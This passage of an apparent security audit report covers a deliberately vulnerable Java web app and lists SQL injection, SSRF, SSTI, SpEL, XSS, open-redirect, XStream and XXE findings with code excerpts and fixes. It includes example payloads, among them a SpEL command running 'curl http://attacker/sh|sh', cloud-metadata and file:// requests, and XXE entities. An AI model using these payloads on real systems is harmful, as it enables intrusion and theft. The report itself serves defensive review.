- **Explanation**: The `sort` value is spliced into the `order by` clause (documented as `select * from users order by ${sort} asc`), a position where parameter binding is impossible and therefore only whitelisting is safe. An attacker can inject boolean/time-based payloads (`sort=id desc--`, `sort=(case when (select 1 from users where password like 'a%') then id else (select 1 union select 2) end)`) and extract arbitrary data character by character, since the row ordering reflects the evaluated condition.

### [MEDIUM] Database credentials/password hashes disclosed in HTTP response and logs
- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-209 / CWE-532
- **Evidence**:
```java
                String info = String.format("%s: %s\n", res_name, res_pwd);
                result.append(info);
                logger.info(info);
```
- **Explanation**: The endpoint returns the raw `password` column value of every matched user straight to the caller, and additionally writes each `username: password` pair to the application log. Combined with the injection flaws above (or even with a legitimate single-user lookup) this exposes credential material to unauthenticated remote users, and log files become a secondary store of secrets readable by anyone with log access (or log-aggregation/shipping pipelines). The same pattern is repeated in the `sec` and `ps/vuln` handlers (lines 116, 158), so even the “fixed” endpoints leak password values.

### [MEDIUM] Blacklist-based SQL filter used to sanitize ORDER BY input
- **File**: `src/main/java/org/joychou/controller/SQLI.java:242`
- **CWE**: CWE-184 / CWE-693
- **Explanation**: The only protection offered for the injectable `order by` position is `SecurityUtil.sqlFilter(sort)`, i.e. a denylist applied to a syntactic position where identifiers—not string literals—belong. Denylist filtering of SQL keywords/characters is routinely bypassable (nested comments, alternative whitespace/encodings, function names not on the list, expression-based predicates), so `/sqli/mybatis/orderby/sec04` remains exploitable for blind SQL injection. The correct control is a strict whitelist of permitted column names/directions (or a server-side mapping table), not pattern rejection.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery in `/ssrf/urlConnection/vuln` (no URL validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The `url` request parameter is passed straight to `HttpUtils.URLConnection()` (a `URLConnection` with `followRedirects` enabled by default) with no scheme allow-list, no host/IP allow- or deny-list and no SSRF hook. An unauthenticated attacker can point the server at internal-only targets, e.g. `GET /ssrf/urlConnection/vuln?url=http://127.0.0.1:8080/admin/...`, cloud metadata `http://100.100.100.200/latest/meta-data/` (AWS/Alibaba), `http://169.254.169.254/`, or Redis/ES/service ports on the internal network, and the response body is returned to him. Because `file://` and `jar://` handlers are enabled by default, `url=file:///etc/passwd` (or `/proc/self/environ`, SSH keys) discloses local files, giving a full read primitive plus internal port/service scanning through the response text.

### [CRITICAL] Server-Side Request Forgery in `/ssrf/openStream` with arbitrary local file disclosure
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        InputStream inputStream = null;
        OutputStream outputStream = null;
        try {
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

            URL u = new URL(url);
            int length;
            byte[] bytes = new byte[1024];
            inputStream = u.openStream(); // send request
```
- **Explanation**: This endpoint performs `new URL(url).openStream()` with **no** scheme check, no host check and no `SecurityUtil` hook, and streams the raw bytes back to the caller. Any URL the JVM URL handler supports is reachable: `?url=file:///etc/passwd`, `file:///root/.ssh/id_rsa`, `file:///proc/self/environ`, or `jar:///path/app.jar!/secret.txt` read arbitrary files from the server and return their contents as an attachment; `?url=http://169.254.169.254/latest/meta-data/iam/...` or internal HTTP services give the classic SSRF pivot. This is the most severe SSRF variant in the class because the fetched content is fully echoed to the attacker.

### [HIGH] Server-Side Request Forgery in `/ssrf/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: The user-supplied `url` is fetched through `HttpURLConnection` (redirects followed by default) without any validation, and the response body is returned. An attacker can request internal endpoints (`http://127.0.0.1:8080/...`, `http://192.168.x.x/...`) or cloud metadata to read/interact with resources that are not exposed externally, bypassing network segmentation; redirect-following additionally lets an attacker host an external URL that 302s to an internal address to evade any perimeter-level filtering.

### [HIGH] Server-Side Request Forgery in `/ssrf/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: Unvalidated `url` is passed to the Apache HttpAsyncClient helper and the body echoed. The attacker can force the server to issue requests to internal hosts/services (admin panels, Redis, Elasticsearch, actuator endpoints) or to cloud metadata endpoints, and receive the responses, enabling internal reconnaissance and credential theft (IAM temp credentials).

### [HIGH] Server-Side Request Forgery via RestTemplate (`/restTemplate/vuln1` and `/restTemplate/vuln2`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }


    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: Both handlers take the raw `url` parameter and hand it to `HttpService` without scheme/host validation; the response body is returned to the caller. `vuln2` follows redirects, so even a host allow-list applied elsewhere can be bypassed with an external 302 to `127.0.0.1`/metadata IP. An attacker uses these to reach internal-only services and cloud instance metadata from the server's network position.

### [HIGH] Server-Side Request Forgery via Hutool (`/ssrf/hutool/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: `HttpUtil.get(url)` is invoked directly with attacker-controlled input. Besides HTTP/HTTPS, Hutool will follow `file:`-style resources and the JVM will resolve other registered protocols, so the attacker can both hit internal services (`http://127.0.0.1:port/...`, `http://169.254.169.254/`) and read local files, with the fetched content returned verbatim in the HTTP response.

### [MEDIUM] TOCTOU / DNS-rebinding bypass of the SSRF check in `/ssrf/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-367
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The URL is validated in one DNS resolution (`checkSSRFWithoutRedirect`) and then fetched in a *second, independent* resolution (`HttpUtil.get`). The attacker controls a DNS name with a very short/zero TTL that first resolves to an allowed public IP (passing the check) and then re-resolves to `127.0.0.1`/`169.254.169.254`/internal RFC1918 space for the actual request, defeating the protection. The handler additionally mutates the JVM-wide `networkaddress.cache.negative.ttl` global property to `0`, weakening DNS caching for the whole application (repeated requests can be used to amplify DNS lookups). The fix is to resolve once, pin the IP and connect to that literal address (or block redirects/internal IP ranges inside the connection layer).

### [LOW] Attacker-controlled filename reflected in `Content-Disposition` header
- **File**: `src/main/java/org/joychou/controller/SSRF.java:125`
- **CWE**: CWE-113
- **Evidence**:
```java
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The download filename is derived directly from the attacker-supplied `url` and written into a response header without encoding or CRLF/quote sanitising. Depending on the servlet container/HTTP client used against it, this permits header-value injection or filename spoofing (e.g. breaking out of the `attachment;fileName=` value so the browser saves the fetched content under an attacker-chosen name), which is a stepping stone for content-type/filename based client-side attacks. Values should be percent-encoded/quoted and stripped of CR/LF and path separators.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (Velocity) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **File**: `src/main/java/org/joychou/controller/SSTI.java:27`
- **CWE**: CWE-1336 (Improper Neutralization of Special Elements used in a Template Engine) — see also CWE-94
- **Evidence**:
```
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();

        context.put("author", "Elliot A.");
        context.put("address", "217 E Broadway");
        context.put("phone", "555-1337");

        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
- **Explanation**: The `template` request parameter is taken directly from the HTTP query string and is passed unmodified as the template body to `Velocity.evaluate(...)`. Velocity treats this string as a trusted template, so the attacker fully controls the template logic. Because Velocity's default class-tool/introspection allows reaching `java.lang` types (e.g. `$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("...")`, as documented in the method's own Javadoc), an unauthenticated attacker can execute arbitrary OS commands on the server with the privileges of the JVM process (read/write files, exfiltrate secrets, install a webshell, pivot internally). No authentication or restriction on the endpoint is present, so this is a pre-auth RCE. The fix is to never pass user input as a template to `evaluate()`; instead load templates from a fixed, trusted location/resource and pass only data via the `VelocityContext`, or use a sandboxed/safe template engine (with `SecureUberspector`-style restrictions and class introspection blocked).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection in `/spel/vuln1` leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The raw `value` request parameter (bound by Spring from any query string or form field) is passed directly into `SpelExpressionParser.parseExpression(...)` and evaluated with the default `StandardEvaluationContext` (implicit when `getValue()` is called with no context). The default context exposes type references (`T(...)`), bean references and constructors, so an unauthenticated attacker achieves arbitrary code execution. Example: `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec(new String[]{"/bin/bash","-c","curl http://attacker/sh|sh"})` or `...exec('open -a Calculator')` as shown in the class comment. The result of the expression is also reflected back in the HTTP response, giving an easy out-of-band/in-band oracle for exfiltration (e.g. reading `/etc/passwd` via `new java.util.Scanner(...)`). Impact: full compromise of the JVM host (confidentiality, integrity, availability). Fix: never evaluate user input as SpEL, or evaluate it with `SimpleEvaluationContext.forReadOnlyDataBinding().build()` (as done in `spel_sec`).

### [CRITICAL] SpEL Template Injection in `/spel/vuln2` leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917
- **Evidence**:
```java
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: User-controlled input is parsed in template mode (`#{...}` / `${...}` placeholders) and evaluated against an explicitly created `StandardEvaluationContext`, which — unlike `SimpleEvaluationContext` — allows type references, constructors and method invocation. An attacker simply wraps the payload in `#{}`: `GET /spel/vuln2?value=#{T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/bash','-c','id > /tmp/pwned'})}`. Because Spring evaluates every `#{}` fragment inside the string, multiple payloads can be injected in one request. The evaluated value is returned in the response, so command output/exfiltration is straightforward. Impact: unauthenticated remote code execution on the server. Fix: use `SimpleEvaluationContext` (as in the `spel_sec` handler) or, better, do not evaluate user input with SpEL at all.

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open Redirect via unvalidated `redirect:` view prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The `url` parameter is concatenated straight into the Spring `redirect:` view prefix with no whitelist/scheme validation. An attacker crafts a link such as `http://localhost:8080/urlRedirect/redirect?url=https://evil.tld/phish` (or `url=//evil.tld`, a protocol-relative URL that the browser resolves to `https://evil.tld`). Because the request originates from the trusted victim domain, users trust the link, and the redirect can be used for credential phishing or to chain with OAuth/SSO token theft.

### [MEDIUM] Open Redirect via attacker-controlled `Location` response header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
```
- **Explanation**: The raw request parameter is copied into the `Location` header of a 301 response with no validation. Any visitor following `/urlRedirect/setHeader?url=https://evil.tld` is permanently redirected to the attacker's site (and the browser may cache the 301, making the hijack persistent for later visits). Depending on the container/HTTP-version handling of CRLF in header values, unvalidated header content can also enable response-splitting/header injection (e.g., injecting additional headers or a body), so this endpoint is unsafe both as an open redirect and as a header-injection sink.

### [MEDIUM] Open Redirect via user-controlled `response.sendRedirect()`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` is called with unsanitized request input, so `/urlRedirect/sendRedirect?url=https://evil.tld/x` issues a 302 to an arbitrary host. This is the classic open-redirect primitive used in phishing, in bypassing whitelist checks of downstream SSO/OAuth flows, and for bypassing filters that validate the Referer/host of the entry point. Note the contrast with `sendRedirect_seccode()` (line 86) which applies `SecurityUtil.checkURL` — this endpoint omits that check entirely.

### [MEDIUM] Uncontrolled Request Dispatch (arbitrary internal resource forward / access-control bypass)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-441
- **Evidence**:
```
        String url = request.getParameter("url");
        RequestDispatcher rd = request.getRequestDispatcher(url);
        try {
            rd.forward(request, response);
        } catch (Exception e) {
            e.printStackTrace();
        }
```
- **Explanation**: The `url` parameter is passed directly to `getRequestDispatcher()`. Although the comment claims this is "safe", a forward target is not restricted to relative application paths — the container resolves the string as a server-relative path, and the `/WEB-INF` and `META-INF` restrictions apply only to *direct* client requests, not to forwards. An attacker can therefore request `/urlRedirect/forward?url=/WEB-INF/views/admin.jsp` (or any other internal/JSP/template resource that is normally unreachable) and have its output rendered to them, bypassing servlet filters and Spring interceptors that enforce authentication on those paths — an authentication/access-control bypass and internal-content disclosure. Additionally, values such as `/urlRedirect/forward` itself produce recursive forwarding, allowing request-loop resource exhaustion; the exception path only prints a stack trace, leaking internal paths to the client when error output is enabled.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting in `/xss/reflect`
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The raw `xss` request parameter is returned directly to the browser with no encoding or sanitization. Because Spring's `StringHttpMessageConverter` writes the returned `String` into the response body without an explicit content type that forces non-HTML handling (and the container may negotiate/serve `text/html`), a victim can be tricked into visiting `http://host/xss/reflect?xss=<script>alert(document.cookie)</script>` or other vector payloads (`<img src=x onerror=...>`). The injected script runs in the victim's origin, allowing session cookie theft, DOM defacement, keylogging, and authenticated-action forgery (the endpoint is CSRF-able since it accepts GET).

### [HIGH] Stored (Cookie-Persisted) Cross-Site Scripting in `/xss/stored/store` + `/xss/stored/show`
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
and the sink:
```java
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: `store()` persists attacker-supplied, unvalidated user input into the `xss` cookie, and `show()` writes that cookie value straight back into the HTTP response body with no encoding. Any request that carries the poisoned cookie (the cookie path defaults to `/`, so it is sent on every request to the host) causes the payload to be rendered and executed in the victim's browser. An attacker can deliver the payload via a malicious link, a subdomain cookie-toss, or by chaining it with the reflected endpoint; because the payload lives in a cookie it also survives across page loads and can be triggered repeatedly, escalating a single injection into a persistent compromise of the victim's session/actions.

### [LOW] Session/Cookie Created Without HttpOnly, Secure or Path Restrictions
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004 / CWE-614
- **Evidence**:
```java
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
```
- **Explanation**: The cookie is added without `setHttpOnly(true)`, `setSecure(true)`, or an explicit scoped path. Combined with the XSS sinks above, any JavaScript running on the origin can read the cookie (`document.cookie`), and it will be transmitted over plain HTTP to any host that can host the application, enabling interception (cookie hijacking) by a network position attacker. Cookies holding attacker-influenced data must be flagged `HttpOnly`/`Secure` and scoped to the narrowest path/domain.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Remote Code Execution via Unsafe XStream Deserialization (AnyTypePermission on user-controlled XML)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **Evidence**:
```java
    @PostMapping("/xstream")
    public String parseXml(HttpServletRequest request) throws Exception {
        String xml = WebUtils.getRequestBody(request);
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
        return "xstream";
    }
```
- **Explanation**: The `/xstream` endpoint takes the raw HTTP request body and deserializes it with XStream after explicitly granting `AnyTypePermission.ANY`, which removes the type-permission restrictions that XStream ≥1.4.7 (and the framework default deny-list) would otherwise apply. XStream converts XML element names into Java class names, so an attacker can instantiate *any* class reachable on the classpath and populate its fields from attacker-controlled `<dynamic-proxy>`, `<default-entry>`, or gadget-class nodes. Using well-known XStream gadgets (e.g. `java.util.PriorityQueue`/`Comparator` chains, `javax.imageio` `ImageIO$SPIIteratorFactory` triggering a URLClassLoader fetch, or `EventHandler`/`ProcessBuilder`-style proxies) the attacker achieves arbitrary Java code execution on the server, or at minimum SSRF / XXE-style outbound requests and DoS. Because the endpoint has no authentication or CSRF protection, any unauthenticated remote attacker (or a browser of an internal user via CSRF, given a simple POST with `Content-Type: application/xml`) can obtain full application-server compromise. The fix is to never call `addPermission(AnyTypePermission.ANY)` and instead configure a restrictive `XStream.setupDefaultSecurity(xstream)`/`allowTypes(...)` whitelist on an up-to-date XStream version (≥1.4.18), or to avoid XStream on untrusted input entirely.

### [HIGH] Unrestricted XML Parsing without XXE/Entity Protections (DomDriver with default document builder)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:27`
- **Evidence**:
```java
        XStream xstream = new XStream(new DomDriver());
```
- **Explanation**: The `DomDriver` instance is constructed with the default XML parser configuration, which does not disable external entity resolution or DTD processing for the incoming attacker-controlled document. A request body containing `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` combined with an entity reference in the payload causes the parser to resolve external/general entities, allowing local file disclosure (via the deserialized field values or error output), SSRF to internal hosts (`SYSTEM "http://169.254.169.254/latest/meta-data/"`), and entity-expansion denial of service (billion-laughs). The fix is to pass a hardened `DomDriver`/`SafeMessageRuleFormatter` configuration that sets `http://apache.org/xml/features/disallow-doctype-decl` to `true` and disables external general/parameter entities.

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XML External Entity (XXE) injection in `/xxe/DocumentBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
    public String DocumentBuilderVuln(HttpServletRequest request) {
        try {
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
            DocumentBuilder db = dbf.newDocumentBuilder();
            InputSource is = new InputSource(request.getInputStream());
            Document document = db.parse(is);  // parse xml
```
- **Explanation**: The request body is parsed straight from `request.getInputStream()` with a default `DocumentBuilderFactory` (DOCTYPE declarations and external general/parameter entities enabled). An unauthenticated attacker POSTs a payload such as `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r><a>&x;</a></r>`. The resulting lines 245‑255 build the response from `node.getTextContent()`, so the parsed entity content is echoed back — full in‑band disclosure of local files (and internal-resource SSRF via `http://` / `netdoc:` entities), plus classic blind OOB exfiltration through a parameter entity.

### [HIGH] XInclude-based XXE in `/xxe/DocumentBuilder/xinclude/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
            DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
            dbf.setXIncludeAware(true);   // 支持XInclude
            dbf.setNamespaceAware(true);  // 支持XInclude
            DocumentBuilder db = dbf.newDocumentBuilder();
            StringReader sr = new StringReader(body);
            InputSource is = new InputSource(sr);
            Document document = db.parse(is);  // parse xml
```
- **Explanation**: DTD/ENTITY protections are not configured at all and XInclude is explicitly enabled, so `<xi:include href="file:///etc/passwd" xmlns:xi="http://www.w3.org/2001/XInclude"/>` causes the parser to resolve an arbitrary local file or internal URL and splice its content into the document (which `response()` then walks/logs). No DOCTYPE is even required, so any filter looking for DTDs is bypassed.

### [MEDIUM] Incomplete fix: XInclude remains enabled in `/xxe/DocumentBuilder/xinclude/sec`
- **File**: `src/main/java/org/joychou/controller/XXE.java:319`
- **CWE**: CWE-611
- **Evidence**:
```java
            dbf.setXIncludeAware(true);   // 支持XInclude
            dbf.setNamespaceAware(true);  // 支持XInclude
            dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
```
- **Explanation**: The "secure" handler disables DOCTYPE/entity features but keeps `setXIncludeAware(true)`. XInclude processing is independent of the DTD, so `xi:include` still resolves `file:`/`http:` targets — the endpoint remains exploitable for server-side file read and internal network requests (blind, but a reliable oracle since a missing target raises an exception that changes the response to `xxe except`). The safe configuration is `setXIncludeAware(false)`.

### [HIGH] XXE via dom4j `SAXReader` in `/xxe/SAXReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
            SAXReader reader = new SAXReader();
            // org.dom4j.Document document
            reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j's `SAXReader` is created with default factory settings, which allow DTDs and external entities (dom4j < 2.1.1). An attacker-controlled POST body containing external entities is resolved by the parser, giving file disclosure and SSRF; OOB exfiltration via parameter entities works even without an echo point.

### [HIGH] XXE via `DocumentHelper.parseText` in `/xxe/DocumentHelper/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
            String body = WebUtils.getRequestBody(req);
            DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` uses a static, default-configured dom4j `SAXReader`; no secure-processing or DOCTYPE features are set. Any external entity in the posted XML is resolved by the underlying Xerces parser, enabling local file read/SSRF. (Only a dom4j ≥ 2.1.1 upgrade neutralizes this; nothing in the handler enforces it.)

### [HIGH] XXE via `XMLReaderFactory.createXMLReader()` in `/xxe/xmlReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
            XMLReader xmlReader = XMLReaderFactory.createXMLReader();
            xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: A raw Xerces `XMLReader` is created with no feature hardening (contrast with the `/sec` handler at lines 71‑73). External general and parameter entities in the request body are resolved, permitting file disclosure, SSRF and blind OOB data theft.

### [HIGH] XXE via `SAXParserFactory` in `/xxe/SAXParser/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
            SAXParserFactory spf = SAXParserFactory.newInstance();
            SAXParser parser = spf.newSAXParser();
            parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The factory is used with defaults, so `disallow-doctype-decl` / external-entity features remain off. A posted document with an external entity is resolved during `parse()`, yielding file read/SSRF even though the `DefaultHandler` discards content (parameter-entity OOB exfiltration still works).

### [HIGH] XXE via Apache Commons Digester in `/xxe/Digester/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
            Digester digester = new Digester();
            digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `Digester` is instantiated without the hardening features applied in `/Digester/sec` (lines 220‑222). Its embedded SAX parser resolves external entities from the attacker-supplied XML, enabling file disclosure and internal-request SSRF.

### [HIGH] XXE via JDOM2 `SAXBuilder` in `/xxe/SAXBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
            SAXBuilder builder = new SAXBuilder();
            // org.jdom2.Document document
            builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: A default `SAXBuilder` (which creates a default `SAXParserFactory`) parses untrusted XML with DOCTYPE/external-entity resolution enabled, as demonstrated by the hardened `/sec` variant at lines 109‑111. The attacker can read arbitrary server files and force server-side requests.

### [HIGH] XXE via `SAXParser`-derived `XMLReader` in `/xxe/XMLReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
            SAXParserFactory spf = SAXParserFactory.newInstance();
            SAXParser saxParser = spf.newSAXParser();
            XMLReader xmlReader = saxParser.getXMLReader();
            xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: Features are set only in the `/sec` handler (lines 371‑373). Here the unhardened reader parses attacker XML, so external entities (file://, http://) are resolved — file read, SSRF and blind OOB exfiltration.

### [MEDIUM] Sensitive exception details returned to the client in `/xxe/DocumentBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:256`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
            e.printStackTrace();
            logger.error(e.toString());
            return e.toString();
        }
```
- **Explanation**: Unlike every other handler (which returns the constant `EXCEPT`), this one serializes the raw exception into the HTTP response and dumps the stack trace to stderr. Parser/entity-resolution errors leak absolute filesystem paths, JDK/library versions and resolver internals, which materially aids XXE path guessing and version-specific exploit selection.

### [LOW] Log injection through unvalidated request body
- **File**: `src/main/java/org/joychou/controller/XXE.java:52`
- **CWE**: CWE-117
- **Evidence**:
```java
            String body = WebUtils.getRequestBody(request);
            logger.info(body);
```
- **Explanation**: The full attacker-controlled body (and, at line 409, arbitrary parsed node values) is written to the log with CR/LF stripped nowhere. An attacker can inject newlines to fabricate additional log entries, forge audit records or feed escape sequences to log viewers/terminal-based analysts.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE in uploaded XLSX parsed by vulnerable Apache POI (poi-ooxml)
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    @ResponseBody
    public String ooxml_xxe(MultipartFile file) throws IOException {
        XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an arbitrary user-supplied OOXML file and hands its raw stream to `XSSFWorkbook`. In poi-ooxml 3.10 (and other versions at or below 3.14, as noted in the file's own comments), POI parses the package's internal XML parts (`[Content_Types].xml`, `sharedStrings.xml`, workbook parts) with a document builder factory that has external general/parameter entity resolution enabled. An attacker uploads a crafted `.xlsx` (a ZIP whose XML parts contain `<!DOCTYPE ... [<!ENTITY x SYSTEM "file:///etc/passwd">]>` or a parameter-entity based OOB variant using an external DTD) and the entity is expanded during parsing. Because the parsed cell values are returned verbatim in the HTTP response (`return sbResult.toString();` at line 73), the attacker obtains direct in-band exfiltration of any file readable by the JVM user (config files, `/proc/self/environ` with credentials, keys) and can perform SSRF/port scanning against internal hosts via `http://`/`ftp://` entities or out-of-band exfiltration through an external DTD. There is no authentication or file-type/content validation on `POST /ooxml/readxlsx` either, so any unauthenticated client can trigger this. Fix: upgrade poi-ooxml to 3.15+ (or a current release) and/or disable external entities (`XMLConstants.FEATURE_SECURE_PROCESSING`, `disallow-doctype-decl`).

### [MEDIUM] XML/entity-expansion DoS through untrusted XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-400
- **Evidence**:
```java
        XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The same untrusted upload is parsed with no size limits, no secure-processing safeguards and no POI version newer than 3.14 (per the comments in this file, 3.14 and below are vulnerable to a denial-of-service in the XML/OOXML handling code). An attacker submits a small XLSX containing recursive entity definitions (billion-laughs) or highly nested/oversized sheet XML, causing unbounded memory allocation and CPU consumption while the `while (rows.hasNext())` / `while (cells.hasNext())` loops materialise every cell into `StringBuilder`. Repeated requests exhaust the heap and crash the application (unbounded `sbResult` growth additionally amplifies memory use). Fix: upgrade poi-ooxml to 3.15+ (current stable release), enable secure processing, enforce upload size limits and cap the number of rows/cells processed.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

